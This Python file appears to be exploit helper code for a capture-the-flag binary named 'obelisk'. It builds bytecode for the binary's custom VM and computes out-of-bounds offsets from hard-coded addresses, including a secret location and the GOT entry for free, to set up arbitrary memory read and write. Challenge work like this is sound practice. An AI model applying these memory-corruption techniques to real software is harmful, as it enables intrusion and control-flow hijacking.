import struct

# opcode raw bytes = case_index XOR 0x5a
def _op(case_index):
    return case_index ^ 0x5a

OP_HALT  = _op(0)
OP_OBJ   = _op(1)
OP_ALLOC = _op(2)
OP_WR    = _op(3)
OP_RD    = _op(4)
OP_WRB   = _op(5)
OP_RDB   = _op(6)
OP_META  = _op(7)
OP_FREE  = _op(8)
OP_LDIMM = _op(9)
OP_OUT   = _op(10)
OP_IN    = _op(11)

def i_halt():
    return bytes([OP_HALT, 0, 0, 0])

def i_obj(idx, reg):
    return bytes([OP_OBJ, idx, reg, 0])

def i_alloc(idx, sizereg):
    return bytes([OP_ALLOC, idx, sizereg, 0])

def i_wr(idx, offreg, valreg):
    return bytes([OP_WR, idx, offreg, valreg])

def i_rd(dest, idx, offreg):
    return bytes([OP_RD, dest, idx, offreg])

def i_wrb(idx, offreg, valreg):
    return bytes([OP_WRB, idx, offreg, valreg])

def i_rdb(dest, idx, offreg):
    return bytes([OP_RDB, dest, idx, offreg])

def i_meta(dest, idx, field):
    return bytes([OP_META, dest, idx, field])

def i_free(idx):
    return bytes([OP_FREE, idx, 0, 0])

def i_ldimm(reg, imm64):
    return bytes([OP_LDIMM, reg, 0, 0]) + struct.pack('<Q', imm64 & 0xFFFFFFFFFFFFFFFF)

def i_out(reg):
    return bytes([OP_OUT, reg, 0, 0])

def i_in(reg):
    return bytes([OP_IN, reg, 0, 0])

class Program:
    def __init__(self):
        self.buf = b""
    def add(self, instr):
        self.buf += instr
        return self
    def halt(self):
        return self.add(i_halt())
    def obj(self, idx, reg):
        return self.add(i_obj(idx, reg))
    def alloc(self, idx, sizereg):
        return self.add(i_alloc(idx, sizereg))
    def wr(self, idx, offreg, valreg):
        return self.add(i_wr(idx, offreg, valreg))
    def rd(self, dest, idx, offreg):
        return self.add(i_rd(dest, idx, offreg))
    def wrb(self, idx, offreg, valreg):
        return self.add(i_wrb(idx, offreg, valreg))
    def rdb(self, dest, idx, offreg):
        return self.add(i_rdb(dest, idx, offreg))
    def meta(self, dest, idx, field):
        return self.add(i_meta(dest, idx, field))
    def free(self, idx):
        return self.add(i_free(idx))
    def ldimm(self, reg, imm64):
        return self.add(i_ldimm(reg, imm64))
    def out(self, reg):
        return self.add(i_out(reg))
    def inp(self, reg):
        return self.add(i_in(reg))
    def bytes_with_header(self):
        return struct.pack('<I', len(self.buf)) + self.buf

# Constants from static analysis of the 'obelisk' binary
DATA0       = 0x4100
HEADER_BASE = 0x40e0
STRIDE      = 0x60
SECRET_ADDR = 0x4060
COUNT_MAX_ADDR = 0x40c0
REGS_ADDR   = 0x4080
DSO_HANDLE  = 0x4008
FREE_GOT    = 0x3f60

def offset_for_pie_addr(target_pie_relative, idxA):
    return (target_pie_relative - DATA0 - idxA * STRIDE) & 0xFFFFFFFFFFFFFFFF

def offset_for_abs_addr(target_abs, pie_base, idxA):
    base = pie_base + DATA0 + idxA * STRIDE
    return (target_abs - base) & 0xFFFFFFFFFFFFFFFF

def header_field_addr(idx, field_delta):
    return HEADER_BASE + idx * STRIDE + field_delta
